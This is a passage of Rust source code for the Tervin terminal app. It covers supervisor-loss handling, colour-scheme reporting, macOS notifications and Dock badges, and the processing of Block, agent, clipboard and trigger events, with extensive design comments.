/// still going, and would offer to run the command again — which is the one thing that
/// must not be suggested about a session somebody may still be able to take back.
pub const SUPERVISOR_LOST_EVENT: &str = "pane://supervisor-lost";

/// The event a pane raises when it starts, or stops, reading input it does not echo.
///
/// The payload is `{ paneId, active }` and the pane id is the *backend's*, the same one
/// `pane://exited` carries — the window keys its panes by its own ids and matches on
/// this one, which is why the listener lives with the pane component rather than in
/// `App.tsx`.
///
/// It exists at all because the state cannot be observed from the window. The signal is
/// the pty master's termios, the master belongs to whichever process opened it, and for
/// a daemon-supervised pane that is not this one.
pub const SECURE_INPUT_EVENT: &str = "pane://secure-input";

/// What a pane is told when this window loses the supervisor holding it.
#[derive(Debug, Clone, Serialize)]
pub struct SupervisorLost {
    /// The supervisor's own id for the pane, which is what the pane matches on.
    pub pane_id: String,
    /// Why the connection ended, in the words of whichever half noticed.
    pub reason: String,
}

/// Mark every pane a lost connection was carrying, and tell each one.
///
/// Installed by [`crate::run`] as the daemon client's disconnect watcher, and called on
/// whichever thread noticed — the client's reader, usually. It does three things and
/// deliberately not a fourth:
///
/// - records the loss on the pane, so anything that asks this process later gets the
///   same answer as the pane on screen;
/// - emits one event per pane, because each pane draws its own sentence and a single
///   window-wide event would leave every pane to guess whether it was one of the ones
///   affected;
/// - leaves the `BlockBuilder` in place. Nothing will feed it again, but `on_session_end`
///   would write a session end that was never observed, and the open Block it would
///   close belongs to a command that may still be running.
///
/// The fourth thing is closing the panes, and it is not done here for the reason
/// `DaemonClient` does not close them either: the children are somewhere this process
/// cannot reach, and a window that tidied them away would be deciding they had ended.
pub fn supervisor_lost(state: &Arc<AppState>, app: &AppHandle, lost: terminal_core::Disconnect) {
    // Recorded first, so nothing can reach this process asking about a pane between the
    // event going out and the record being written.
    for pane_id in state.note_supervisor_lost(&lost) {
        // Any secure-input claim about this pane stops being an observation the moment
        // the connection carrying it goes. The pane may well still be at a `sudo`
        // prompt — this process simply cannot see, and a gate held on a reading that
        // has stopped arriving is a stale observation presented as a current one. The
        // pane's own banner says the window has lost sight of it, which is the honest
        // sentence; this one would have been a guess.
        state.set_secure_input(&pane_id, false);
        let _ = app.emit(
            SUPERVISOR_LOST_EVENT,
            SupervisorLost {
                pane_id: pane_id.to_string(),
                reason: lost.reason.clone(),
            },
        );
    }

    // One line in the log whatever the window does with it, because a disconnection
    // that produced no visible pane — every pane already closed, say — would otherwise
    // leave no record anywhere of why the next spawn had to find a daemon again.
    tracing::warn!(
        panes = lost.panes.len(),
        "lost the connection to the pane supervisor: {}",
        lost.reason
    );
}

/// Whether this launch is a shell Tervin may rewrite the arguments of.
///
/// `Shell::detect` answers a question about a *name*, and injection needs one about a
/// launch. Three cases, and the middle one is the repair:
///
/// - No `program`: the ordinary login shell, which Tervin composed itself.
/// - A `program` that ends at a prompt: `Connections → Shells` resolves a profile to
///   `/bin/zsh` and puts it on the pane as `program`. That used to be read as a
///   managed command, so injection was skipped and the pane was told it "was opened
///   to run `/bin/zsh`, not a shell on this machine" — false in both halves, and it
///   argued against the one repair that would have worked.
/// - A `program` that does not: `bash -c 'make'` and `sh deploy.sh` name a shell and
///   run one thing. Injection adds `--init-file` and `-i`, which would make a launch
///   interactive that must not be.
///
/// The third case is decided by `nested::classify_argv` rather than by a rule spelled
/// out again here, because it is the same question the pane's own integration state
/// asks about the same argv, and two spellings of it would eventually disagree.
fn injectable_launch(program: &Option<String>, launch_argv: &[String]) -> bool {
    if program.is_none() {
        return true;
    }
    matches!(
        block_engine::nested::classify_argv(launch_argv),
        Some(env) if env.kind == block_engine::NestedKind::Subshell
    )
}

/// What a pane opened to run a command is told about its shell hook.
///
/// Deliberately a statement about Tervin's own action and nothing else. Whether
/// Blocks form in a pane running `ssh` is a fact about a machine this process has
/// never contacted, and a note that answered it here would be guessing; the answer
/// arrives later, from bytes, on `pane://integration`.
fn managed_command_note(program: &str) -> String {
    format!(
        "Tervin did not install its shell hook in this pane: it was opened to run `{program}`, not a shell on this machine. Blocks form here only if whatever that reaches reports prompt boundaries itself."
    )
}

/// Answer a program's light/dark question, and remember whether it wants updates.
///
/// The reply is written back as *input* to the program, which is how terminal status
/// reports work — so it goes through the same path as a keystroke.
///
/// Public because it is half a claim that only holds end to end. `pty_spawn`'s sink is
/// the only caller that ships, and `tests/system_color_scheme.rs` is the other: it puts
/// this on a sink over a real PTY so "a program that enabled 2031 is told when the
/// theme follows the system" is asserted through the same two functions the app runs,
/// rather than against a copy of them.
pub fn answer_color_scheme(state: &Arc<AppState>, chunk: &terminal_core::PtyChunk) {
    let has_query = chunk
        .queries
        .iter()
        .any(|q| matches!(q, terminal_core::TerminalQuery::ColorScheme { .. }));

    let scheme = {
        let mut cs = state.color_scheme.lock();
        // Subscription is carried on every chunk rather than inferred from a change, so
        // a pane that enabled the mode before Tervin started watching is still known.
        if chunk.color_scheme_updates {
            cs.subscribers.insert(chunk.pane_id.clone());
        } else {
            cs.subscribers.remove(&chunk.pane_id);
        }
        cs.scheme
    };

    if has_query {
        if let Err(e) = state.terminals.write(&chunk.pane_id, scheme.report()) {
            tracing::debug!("could not answer a colour-scheme query: {e}");
        }
    }
}

/// Tell every subscribed pane that the theme changed.
///
/// Called from the UI when the theme changes, because the UI owns the themes and the
/// backend only learns the resulting background colour. That includes a change the user
/// did not make by hand: with "follow the system light/dark setting" on, a change to the
/// OS appearance reaches here by the same route as a click in Settings, so there is one
/// path that reports to programs rather than two that could disagree.
#[tauri::command]
pub fn color_scheme_set(state: State<'_, Arc<AppState>>, dark: bool) -> Result<usize> {
    Ok(set_color_scheme(&state, dark))
}

/// The body of [`color_scheme_set`], reachable without a Tauri `State`.
///
/// Split out for the reason the theme-file helpers are: a `State` cannot be built
/// outside a running app, so a test that wanted this had the choice of asserting
/// against a reimplementation of it or asserting nothing. The command above is now
/// three lines and this is what both it and `tests/system_color_scheme.rs` run.
///
/// Returns how many panes were actually written to, which is the honest number: it
/// counts writes that landed, not subscriptions on the books.
pub fn set_color_scheme(state: &Arc<AppState>, dark: bool) -> usize {
    let scheme = if dark {
        terminal_core::ColorScheme::Dark
    } else {
        terminal_core::ColorScheme::Light
    };

    let subscribers = {
        let mut cs = state.color_scheme.lock();
        // Nothing to report when it has not actually changed. Programs redraw on this,
        // so a spurious report is a visible flicker.
        if cs.scheme == scheme {
            return 0;
        }
        cs.scheme = scheme;
        cs.subscribers.iter().cloned().collect::<Vec<_>>()
    };

    let mut told = 0;
    for pane in subscribers {
        // A pane that has since exited simply fails to write; that is not an error worth
        // reporting, and the next chunk would have dropped it anyway.
        if state.terminals.write(&pane, scheme.report()).is_ok() {
            told += 1;
        }
    }
    told
}

/// Whether the operating system is set to light or dark.
///
/// An observation, never a setting, and the difference is the point: Tervin follows
/// this only if the user turned sync on, and the theme in force stays the UI's
/// decision. So the answer travels up rather than being applied here.
///
/// It could not be answered honestly until recently. `tauri.conf.json` pinned
/// `"theme": "Dark"` on the main window, which on macOS forces `NSApp`'s appearance —
/// this would have said "dark" for ever, on a machine set to light, and
/// `tauri://theme-changed` would never have fired. Removing the pin is what makes both
/// halves real, and it is why the native title bar now follows the OS for everyone.
#[tauri::command]
pub fn system_appearance(window: tauri::Window) -> Result<&'static str> {
    let theme = window
        .theme()
        .map_err(|e| CommandError::new("system_appearance", e))?;
    match theme {
        tauri::Theme::Light => Ok("light"),
        tauri::Theme::Dark => Ok("dark"),
        // `Theme` is `#[non_exhaustive]`, so a variant added by a later Tauri arrives
        // here with no theme of Tervin's to map onto. Refused by name rather than
        // rounded to one of the two: the UI treats an error as "not observed" and stays
        // on the theme the user chose, which is the honest reading of not knowing.
        other => Err(CommandError::new(
            "system_appearance",
            format!("this build does not recognise the window theme {other:?}"),
        )),
    }
}

/// What Tervin's macOS integration is, row by row and level by level.
///
/// Beside `system_appearance` because it asks the window the same question, and for the
/// same reason: the row that says Tervin follows the system light/dark setting is
/// `Supported` only where this window answered. Everything else in
/// [`crate::macos::macos_status`] is a fact about what is in the build, which is stated
/// there rather than probed here.
///
/// Never an error. A section that could not be read would leave the whole macOS surface
/// as a blank, and a blank is the silent absence this product treats as a defect — an
/// unreadable window theme is one row's stated absence, not the section's.
#[tauri::command]
pub fn macos_status(window: tauri::Window) -> crate::macos::MacosStatus {
    // An unrecognised variant is `None` rather than a guess, exactly as
    // `system_appearance` refuses to round one to light or dark.
    let observed = match window.theme() {
        Ok(tauri::Theme::Light) => Some("light"),
        Ok(tauri::Theme::Dark) => Some("dark"),
        _ => None,
    };
    crate::macos::macos_status(observed)
}

/// Put the number of agents waiting on you on the Dock icon.
///
/// The count arrives from the window rather than being recomputed here, and that is the
/// point of the command rather than a shortcut around it. `threadsNeedingUser` in
/// `ui/src/lib/store.ts` is what the chip in the bar and the Deck's "Waiting on you"
/// heading are both drawn from; pushing that same number makes "the badge matches the
/// Deck" true by construction, where a second count in Rust would be a second answer
/// that agrees until the two partitions drift. `ThreadState::needs_user` is the mirror
/// this side, and `threadstate.grouping.test.ts` fails when the two stop agreeing.
///
/// Zero clears the badge instead of drawing one — [`crate::macos::dock::badge_for`] says
/// why that is Tervin's decision and not the platform's.
#[tauri::command]
pub fn dock_badge_set(window: tauri::Window, count: usize) -> Result<()> {
    window
        .set_badge_count(crate::macos::dock::badge_for(count))
        .map_err(|e| CommandError::new("dock_badge_set", e))
}

/// The window a notification decision is made about.
///
/// `tauri.conf.json` gives the one window this label, and `crate::hotkey` reads it for
/// the same reason: a decision about whether the user is watching is a decision about a
/// window, and there is exactly one to ask. It lives in `window.rs`, which is where the
/// decision about what closing that window means also lives.
use crate::window::MAIN_WINDOW;

/// Tell the user a long command finished, when they were not there to watch it.
///
/// Split in two on purpose. Whether to notify is
/// [`crate::macos::notify::should_notify_long_command`], which is pure and held by
/// `tests/notification_policy.rs`; whether anything is delivered is
/// [`crate::macos::notify::post`], which does nothing at all in a process with no
/// application bundle — every test binary and the binary `tauri dev` runs. The rule is
/// the half a test can assert; nobody has seen the other half.
///
/// Called from the thread that persists the finished Block rather than from the PTY
/// pump: `is_focused` crosses to the main thread and waits for an answer, and the pump
/// is where a stall shows up as the terminal freezing.
fn notify_long_command(
    app: &AppHandle,
    block: &block_engine::Block,
    prefs: crate::macos::notify::NotificationPrefs,
) {
    if app.get_webview_window(MAIN_WINDOW).is_none() {
        // macOS keeps an application running with no window open. There is nothing for
        // the user to have been looking away from, and nothing that separates a command
        // they walked away from from one they closed the window on.
        return;
    }
    // Every window, the quick terminal's included: a command watched to its end there was
    // watched. A window that cannot answer is read as focused, which is the direction that
    // stays quiet. The other default would post a banner for every command on a build
    // where `is_focused` never answers, and an unwanted notification is not undone by the
    // next one being correct.
    let focused = crate::window::in_front(
        app.webview_windows()
            .values()
            .map(|window| window.is_focused().ok()),
    );
    // Slack's cell follows the desktop's rule for what counts as a long command finished
    // out of sight, and is read inside.
    if crate::macos::notify::should_notify_long_command(
        block.duration_ms,
        focused,
        crate::macos::notify::NotificationPrefs {
            long_command: true,
            ..prefs
        },
    ) {
        crate::connect::notify(
            crate::connect::Event::LongCommand,
            crate::connect::Context {
                thread_id: block.thread_id.as_ref().map(|t| t.as_str().to_string()),
                command: Some(first_line(&block.command)),
                ..Default::default()
            },
        );
    }
    if !crate::macos::notify::should_notify_long_command(block.duration_ms, focused, prefs) {
        return;
    }

    let outcome = match block.status {
        BlockStatus::Succeeded => "Succeeded",
        BlockStatus::Failed => "Failed",
        BlockStatus::Interrupted => "Interrupted",
        // `Running` does not reach a `Finished` event, and `Unknown` is a shell that
        // exited mid-command. Both are "it ended and Tervin cannot say how", which is
        // what the word says rather than a verdict neither has earned.
        BlockStatus::Running | BlockStatus::Unknown => "Finished",
    };
    // Present by construction: the rule above is false for a Block with no duration.
    let ran_for = crate::macos::notify::describe_duration(block.duration_ms.unwrap_or(0));

    let _ = crate::macos::notify::post(&crate::macos::notify::Notification {
        title: format!("{outcome} after {ran_for}"),
        // The directory as well as the command, because the command alone does not say
        // which of several panes it was: `cargo test` is the same sentence in every
        // checkout on the machine.
        body: format!("{}\n{}", first_line(&block.command), block.cwd),
        // One group for every long command, so a run of them left while the user is away
        // collapses into one entry. Five separate lines would be five things to dismiss
        // and the last one is the one they came back for.
        group: "tervin.long-command".to_string(),
        // No buttons and no named identifier. A finished command has nothing left to
        // decide, and a fresh id per post is what keeps two of them from overwriting
        // one another silently.
        category: None,
        id: None,
    });
}

/// Say that a Thread has stopped, once, and only when it really has.
///
/// No focus check, unlike a long command: a Thread that failed is a thing to know about
/// whichever surface is on screen, and macOS decides for itself whether a banner is
/// presented while Tervin is frontmost. Slice 18.1c gave Tervin a notification centre
/// delegate and deliberately did not implement `willPresentNotification` on it, so that
/// default still stands.
///
/// `task_title` is what a person recognises the Thread by. It is passed in rather than
/// read here because the two callers already hold it at different costs: one has it in
/// hand, the other has to ask the database.
/// Run `job` on the blocking pool and wait for it, naming it if it panicked: the event loop
/// goes on to the next event either way, and a panic said nowhere else is lost (#502).
async fn off_the_loop(what: &str, job: impl FnOnce() + Send + 'static) {
    if let Err(e) = tokio::task::spawn_blocking(job).await {
        tracing::error!("{what} failed: {e}");
    }
}

fn notify_thread_end(
    thread_id: &ThreadId,
    state: tervin_core::ThreadState,
    task_title: Option<&str>,
    prefs: crate::macos::notify::NotificationPrefs,
) {
    // Slack's cells are read inside, and a state that is not an end raises nothing.
    if let Some(event) = crate::connect::thread_event(state) {
        crate::connect::notify(
            event,
            crate::connect::Context {
                thread_id: Some(thread_id.as_str().to_string()),
                thread_title: task_title
                    .map(str::trim)
                    .filter(|t| !t.is_empty())
                    .map(first_line),
                ..Default::default()
            },
        );
    }
    // Both halves of "should this be said" — the switch and the terminal-state check —
    // are inside `should_notify_thread_end`, so a caller cannot satisfy one and forget
    // the other.
    if !crate::macos::notify::should_notify_thread_end(state, prefs) {
        return;
    }

    let _ = crate::macos::notify::post(&crate::macos::notify::Notification {
        // "Thread completed", "Thread failed", "Thread interrupted", "Thread
        // disconnected" — the Deck's own words for the same four states, so a banner and
        // the surface behind it do not describe one event two ways.
        title: format!("Thread {}", state.label().to_lowercase()),
        body: match task_title.map(str::trim).filter(|t| !t.is_empty()) {
            Some(title) => first_line(title),
            // A Thread Tervin observed in a pane rather than started has no title until
            // its transcript names one. The id is at least what the Deck lists it under.
            None => thread_id.as_str().to_string(),
        },
        // Grouped per Thread, so one agent leaves one entry however many times it is
        // resumed and finishes again.
        group: thread_id.as_str().to_string(),
        // Nothing to answer: a Thread that has stopped is a fact, not a question.
        category: None,
        id: None,
    });
}

/// Where every open pane of the calling window sits, sent whenever that changes (#151).
///
/// The whole list each time, so a closed pane leaves it and no attach path has to carry a
/// place of its own. Kept per window (#330), so one window's list does not replace
/// another's. Its one reader is [`notify_program`].
#[tauri::command]
pub fn pane_places(
    state: State<'_, Arc<AppState>>,
    window: tauri::Window,
    places: Vec<crate::macos::notify::program::Place>,
) {
    state
        .pane_places
        .lock()
        .insert(window.label().to_string(), places);
}

/// Raise a program's notification as a banner, when the person switched that on.
///
/// The rule is [`crate::macos::notify::program::should_notify_program`] and the banner
/// is [`crate::macos::notify::program::banner`]; this only gathers what they read. The
/// map is locked across the decision and the record so that two notifications from one
/// pane arriving together cannot both pass the ten-second check.
fn notify_program(state: &AppState, app: &AppHandle, pane_id: &PaneId, title: &str, body: &str) {
    use crate::macos::notify::{self, program};
    if app.get_webview_window(MAIN_WINDOW).is_none() {
        // No window means nothing a click could bring forward, and nothing to have been
        // looking away from: `notify_long_command`'s reason.
        return;
    }
    // Every window, as `notify_long_command` asks it: a program notifying from the
    // quick terminal while it is being looked at is being looked at.
    let focused = crate::window::in_front(
        app.webview_windows()
            .values()
            .map(|window| window.is_focused().ok()),
    );
    let mut last = state.program_banners.lock();
    let since = last.get(pane_id).map(|at| at.elapsed());
    if !program::should_notify_program(state.notification_prefs(), focused, since) {
        return;
    }
    last.insert(pane_id.clone(), std::time::Instant::now());
    drop(last);
    let place = {
        let places = state.pane_places.lock();
        places
            .values()
            .flatten()
            .find(|p| p.pane_id == pane_id.as_str())
            .cloned()
    };
    let _ = notify::post(&program::banner(
        pane_id.as_str(),
        place.as_ref(),
        title,
        body,
    ));
}

/// A notice a pane asked for, by OSC 9, 99 or 777 or by `tervin ctl notify` (#558): one path,
/// so the person's switches decide both.
///
/// Always forwarded for the UI to show in its own notice rail. Raised as a system notification
/// only when the person turned on the switch for it: a process asking for one is not the same as
/// the person wanting one, and the sequence can arrive from a remote host. `notify_program`
/// decides.
pub(crate) fn raise_program_notice(
    state: &Arc<AppState>,
    app: &AppHandle,
    pane_id: PaneId,
    title: String,
    body: String,
) {
    // Noted for the menu bar extra first, because the emit below is one of the events it
    // rebuilds on (spec 050).
    crate::macos::menu_bar::note_program_notification(state, &pane_id, &title, &body);
    // To the pane's own window (#330): a notice in every window would say a pane is there that
    // is not.
    let _ = app.emit_to(
        crate::window::owner_of(state, &pane_id),
        "pane://notification",
        serde_json::json!({
            "paneId": pane_id.as_str(),
            "title": title,
            "body": body,
        }),
    );
    // Off the caller's thread, for `notify_long_command`'s reason: the prefs are a database
    // read and `is_focused` waits on the main thread.
    let state = state.clone();
    let app = app.clone();
    std::thread::spawn(move || notify_program(&state, &app, &pane_id, &title, &body));
}

/// Persist finished Blocks and forward Block activity to the UI.
fn handle_block_events(state: &Arc<AppState>, app: &AppHandle, events: Vec<BlockEvent>) {
    for event in events {
        match event {
            BlockEvent::Started(block) => {
                state.blocks.started(&block);
                let _ = app.emit("block://started", &block);
            }
            BlockEvent::Progress {
                block_id,
                total_bytes,
            } => {
                state.blocks.progress(&block_id, total_bytes);
                // Progress is high-frequency; the UI throttles its own redraw.
                let _ = app.emit(
                    "block://progress",
                    serde_json::json!({ "blockId": block_id.as_str(), "totalBytes": total_bytes }),
                );
            }
            BlockEvent::Finished(block) => {
                // Before the write, so `ctl wait-block` hears the end without waiting on disk.
                state.blocks.finished(&block);
                // Writing is blocking; keep it off the PTY pump thread's caller.
                let store = state.store.clone();
                let app = app.clone();
                let to_emit = block.clone();
                // Taken here rather than inside the thread, so it happens in the
                // ordering the events arrived in: every `TriggerFired` this Block will
                // ever produce was pushed before this event, and taking on a thread
                // could run after the next command's matches had started queueing.
                let captures = state.captures.take(&block.id);
                // Reserved here, in the order the shell finished its Blocks, and not on the
                // thread below: two of those race, and the later Block could take the older
                // dispatch of the same line (#306). Settled on that thread, which may wait for
                // a write still under way (#586). A claim spent on a Block whose upsert then
                // fails was still that Block's dispatch.
                let reserved = block.ended_at.and_then(|_| state.origins.reserve(&block));
                let origins = Arc::clone(&state.origins);
                std::thread::spawn(move || {
                    match store.upsert_block(&block) {
                        Ok(()) => {
                            // After the Block is on disk, so a write slow to settle delays
                            // only its Run.
                            let claimed = origins.settle(reserved, &block);
                            // The ledger row, after the Block it points at is on disk and
                            // before anything is announced. The order matters in one
                            // direction only: a Run naming a Block that was never written
                            // would be a pointer to nothing, and the reverse — a Block
                            // with no Run — is a gap the ledger can survive.
                            //
                            // A failure is logged rather than propagated, for the reason
                            // the Block's own failure below is: this runs on a detached
                            // thread with nobody to return to. It is logged at `warn`
                            // rather than `debug` because a ledger that silently stopped
                            // recording is the one failure this feature cannot tolerate.
                            if let Err(e) =
                                crate::ledger::record_claimed_block(&store, claimed, &block)
                            {
                                tracing::warn!(
                                    "block {} ran but could not be recorded in the ledger: {e}",
                                    block.id
                                );
                            }
                            // Before the emit, not after: the panel reads the
                            // annotations when a Block appears, and a capture written a
                            // moment later would need a second read nothing asks for.
                            //
                            // Only once the Block is actually in the database. An
                            // annotation on one that is not there is refused by name
                            // and by the foreign key, so the order is the feature.
                            if let Some(captures) = captures {
                                crate::trigger_capture::write(&store, &block.id, captures);
                            }
                        }
                        Err(e) => {
                            // The captures go with it. There is nothing to anchor them
                            // to, and the Block itself is the thing that was lost.
                            tracing::warn!("could not persist block {}: {e}", block.id);
                            // Its dispatch still, spent, and not left reserved for ever.
                            let _ = origins.settle(reserved, &block);
                        }
                    }
                    let _ = app.emit("block://finished", &to_emit);
                    // After the emit, not before: the tab strip's own marker is the
                    // thing the user sees when they do come back, and it should not wait
                    // on a round trip to Notification Center to appear.
                    // Read from the store this thread already holds rather than from
                    // `AppState`, which cannot cross into it — the same row either way,
                    // because `notification_prefs_in` is the one reader.
                    notify_long_command(
                        &app,
                        &to_emit,
                        crate::state::notification_prefs_in(&store),
                    );
                });
            }
            BlockEvent::CwdChanged { pane_id, cwd, host } => {
                // Recorded before it is announced, so a `cd` is in the recent list even
                // if the UI is not listening yet.
                //
                // Only local directories: a path on a remote host does not exist here, and
                // offering to `cd` into it from a local pane would fail.
                if host.is_none() {
                    let store = state.store.clone();
                    let path = cwd.clone();
                    std::thread::spawn(move || {
                        if let Err(e) = store.record_directory(&path) {
                            tracing::debug!("could not record {path}: {e}");
                        }
                    });
                }
                let _ = app.emit(
                    "pane://cwd",
                    serde_json::json!({ "paneId": pane_id.as_str(), "cwd": cwd, "host": host }),
                );
            }
            BlockEvent::AgentActivity { pane_id, activity } => {
                // Reading a transcript is blocking file I/O and this runs on the PTY
                // pump, where a stall shows up as the terminal freezing. Off the
                // thread it goes.
                let state = state.clone();
                let app = app.clone();
                std::thread::spawn(move || {
                    let observation = state.pane_agents.observe(&activity, &pane_id, &state.store);

                    if let Some(thread) = &observation.thread {
                        match state.store.upsert_thread(thread) {
                            // Forgotten while its agent runs on: not drawn back either (#130).
                            Err(block_engine::StoreError::Forgotten(_)) => {}
                            Err(e) => {
                                tracing::warn!("could not persist observed thread: {e}");
                                let _ = app.emit("thread://observed", thread);
                            }
                            Ok(()) => {
                                let _ = app.emit("thread://observed", thread);
                            }
                        }
                    }
                    for event in &observation.events {
                        match state.store.append_event(event, None) {
                            Err(block_engine::StoreError::Forgotten(_)) => {}
                            Err(e) => {
                                tracing::warn!("could not persist observed event: {e}");
                                let _ = app.emit("thread://event", event);
                            }
                            Ok(()) => {
                                let _ = app.emit("thread://event", event);
                            }
                        }

                        // A session someone ran themselves gets Blocks too. Its commands
                        // come from the transcript, so they arrive as `tool.requested`
                        // rather than `command.started` — the bridge ignores what it does
                        // not recognise, which keeps this a single code path.
                        if let Some(thread_id) = &event.thread_id {
                            let update = state.agent_blocks.observe(thread_id, event);
                            if update.started.is_some()
                                || update.finished.is_some()
                                || !update.abandoned.is_empty()
                            {
                                crate::agent_blocks::apply(
                                    &state.store,
                                    &state.blocks,
                                    &app,
                                    update,
                                );
                            }
                        }
                    }
                    // The turn's end is not an event here: a call it left open has no
                    // result coming, and is closed with no Run (#303).
                    if let Some((thread_id, tervin_core::ThreadState::Idle)) = &observation.state {
                        let update = state.agent_blocks.turn_ended(thread_id);
                        if !update.abandoned.is_empty() {
                            crate::agent_blocks::apply(&state.store, &state.blocks, &app, update);
                        }
                    }
                    if let Some((thread_id, thread_state)) = &observation.state {
                        let _ = app.emit(
                            "thread://state",
                            serde_json::json!({
                                "threadId": thread_id.as_str(),
                                "state": thread_state,
                                "label": thread_state.label(),
                            }),
                        );

                        // An agent someone started in a pane, which has just stopped.
                        // The rule lives in `notify_thread_end`; it is asked here as
                        // well so a Thread that merely moved from Reading to Editing
                        // does not cost a database read per transition.
                        //
                        // Read back rather than taken from `observation.thread`, which
                        // is only set on the observation that first identified the
                        // Thread — the one that ends it is a later one.
                        if thread_state.is_terminal() {
                            let known = state.store.get_thread(thread_id).ok().flatten();
                            notify_thread_end(
                                thread_id,
                                *thread_state,
                                known.as_ref().map(|t| t.task_title.as_str()),
                                state.notification_prefs(),
                            );
                        }
                    }
                });
            }

            BlockEvent::TitleChanged { pane_id, title } => {
                // Shaped like `pane://cwd` and for the same reason: the pane component
                // is the only place that knows both this id — the one `pty_spawn` made
                // — and the id the UI gave the pane before its shell existed.
                //
                // Already de-duplicated by the builder, so one of these is one real
                // change rather than another prompt redraw.
                //
                // Kept on the pane record as well, for the one reader that is not the
                // tab strip: `list-panes` on the control socket answers from the host.
                // Same event, so the two views cannot disagree.
                if let Some(pane) = state.panes.write().get_mut(&pane_id) {
                    pane.title = Some(title.clone());
                }
                let _ = app.emit(
                    "pane://title",
                    serde_json::json!({ "paneId": pane_id.as_str(), "title": title }),
                );
            }

            BlockEvent::NotificationRequested {
                pane_id,
                title,
                body,
            } => {
                raise_program_notice(state, app, pane_id, title, body);
            }

            BlockEvent::ClipboardRequested {
                pane_id,
                host,
                selection,
                bytes,
            } => {
                // Surfaced, never performed here: a remote host must not be able
                // to take the local clipboard without the user seeing it.
                //
                // Named by pane for the reason `pane://cwd` is — the pane component is
                // the one place that holds both this id and the one the UI gave the
                // pane — and by host because that is what an answer is remembered
                // about. `text` is lossy on purpose: a clipboard write is text, and a
                // sequence that is not valid UTF-8 is still something the person
                // deciding should be shown rather than an error they cannot act on.
                let _ = app.emit(
                    "clipboard://requested",
                    serde_json::json!({
                        "paneId": pane_id.as_str(),
                        "host": host,
                        "selection": selection,
                        "text": String::from_utf8_lossy(&bytes),
                        "bytes": bytes.len(),
                    }),
                );
            }

            BlockEvent::IntegrationChanged { pane_id, state } => {
                // Named by pane for the reason `pane://cwd` is: the pane component is
                // the one place that holds both this id and the one the UI gave the
                // pane before its shell existed.
                //
                // Emitted synchronously, unlike the store writes above. These states
                // describe one pane over time — a guess, its confirmation, and the
                // recovery — and a thread each could deliver them in an order that
                // never happened, leaving a pane that has come back saying it is
                // still blind.
                let _ = app.emit("pane://integration", integration_payload(&pane_id, &state));
            }

            BlockEvent::ClipboardReadRefused {
                pane_id,
                host,
                selection,
            } => {
                // The whole of Tervin's response to an OSC 52 read: say so. Nothing is
                // written back to the pane, here or anywhere — answering would hand the
                // local clipboard to whatever asked, which over SSH is another machine.
                let _ = app.emit(
                    "clipboard://read-refused",
                    serde_json::json!({
                        "paneId": pane_id.as_str(),
                        "host": host,
                        "selection": selection,
                    }),
                );
            }

            BlockEvent::TriggerFired {
                pane_id,
                block_id,
                trigger,
                project,
                line,
                text,
            } => {
                // Both of the things a match needs from the trigger set are read from
                // the set *in force now*, by id — a trigger the user deleted between
                // the match and this line asks for nothing, which is the honest reading
                // of a trigger that no longer exists. The same argument
                // `PendingCaptures::observe` makes, and one lock rather than two.
                let triggers = state.triggers();

                // Capture first, because it is the one action with a deadline: the
                // Block this match points at may finish on the very next event, and the
                // note has to be queued before it does. Queueing is a lock and a push —
                // nothing is written here, see `trigger_capture`.
                state.captures.observe(
                    &triggers.compiled,
                    block_id.as_ref(),
                    line,
                    &trigger.id,
                    &trigger.name,
                    &text,
                );

                // Asked only when the trigger that matched came from a project's
                // `.tervin/`. A match from a trigger the user wrote in Settings has no
                // reason to pay for it, nor to be gated by an answer about somebody else's
                // repository.
                let (project_consent, answers) = match &project {
                    Some(read) if trigger.source == block_engine::TriggerSource::Project => {
                        state.match_answer(read)
                    }
                    _ => (crate::state::Consent::Unasked, 0),
                };

                // Emitted synchronously, unlike the store writes above: a match is a few
                // hundred bytes the UI already has a rail for, and a thread per match
                // would cost more than the match did.
                // To the pane's own window only (#330): a trigger's `run` and
                // `start_thread` are carried out by whichever window hears this, so two
                // windows hearing it would run them twice.
                let _ = app.emit_to(
                    crate::window::owner_of(state, &pane_id),
                    "trigger://fired",
                    trigger_fired_payload(
                        &triggers.compiled,
                        project_consent,
                        &pane_id,
                        block_id.as_ref(),
                        &trigger,
                        project.as_ref(),
                        line,
                        &text,
                        || {
                            state.note_match(crate::state::MatchedTrigger {
                                trigger: Arc::clone(&trigger),
                                project: project.clone(),
                                answers,
                            })
                        },
                    ),
                );
            }

            BlockEvent::TriggersSuppressed { pane_id, count } => {
                // The cap being reached is a fact about this pane, so it travels with
                // the pane rather than being logged where nobody will read it. The
                // count is here for a surface that wants the number; the rail says one
                // fixed sentence, because a notice per chunk carrying a different
                // number is the same flood one layer up.
                let _ = app.emit_to(
                    crate::window::owner_of(state, &pane_id),
                    "trigger://suppressed",
                    serde_json::json!({ "paneId": pane_id.as_str(), "count": count }),
                );
            }
        }
    }
}

/// What the UI is told about one trigger matching one line.
///
/// What happens to this is the notify action, for a trigger that asked for one — see
/// `notify` below; the capture queued beside it, for a
/// trigger that asked for one; for a trigger naming `run`, the commands in `run`, put to
/// Tervin Rules by `ui/src/lib/triggers.ts` and submitted at the pane's prompt only if a
/// rule or a person allows them; and for one naming `start_thread`, a Thread started in
/// the same file once this match's Block has finished, carrying that Block's output.
/// **Nothing here has been run and nothing has been sent anywhere.** Highlight is not a
/// separate mechanism: a capture *is* the mark, drawn on the Block's output where an
/// annotation is drawn.
///
/// `run` and `startThread` are read from the set in force *now*, by id, which is the
/// same lookup `PendingCaptures::observe` makes and for the same reason: a trigger the
/// user deleted between the match and this call asks for nothing. Carried on the event
/// rather than looked up by the renderer, because a second copy of the set there could
/// disagree with the one that actually matched — in the direction of running a command,
/// or attaching output, that the user had just removed.
///
/// `notify` says whether this trigger asked for the line in the notice rail, and is read
/// the same way and for the same reason. It used to be nothing at all: the rail said one
/// line for every match whatever the trigger asked for, which made `notify` a switch that
/// changed nothing and let a committed `.tervin/` trigger put its author's name and a
/// line of the reader's own output on screen without the directory's listing ever saying
/// it would. It is *not* gated by `withheld`, because saying so runs nothing and sends
/// nothing.
///
/// `attachOutput` travels with each `startThread` entry rather than being applied here,
/// because the refusal it produces has to name the trigger that asked. Filtering the
/// opted-out ones out on this side would leave the renderer unable to tell a trigger
/// that asked and said no from one that never asked at all, and the difference is the
/// whole of the consent question.
///
/// `blockId` and `line` are null together, and mean there is no Block to point at
/// rather than that the match had no position. See [`BlockEvent::TriggerFired`].
///
/// A trigger out of `.tervin/` matched, and the two actions that leave the pane were
/// not carried on the event because the directory it came from is not enabled.
///
/// `withheld` is null for every other match, including a project trigger that only
/// reports: nothing was held back from those. When it is set, `run` and `startThread`
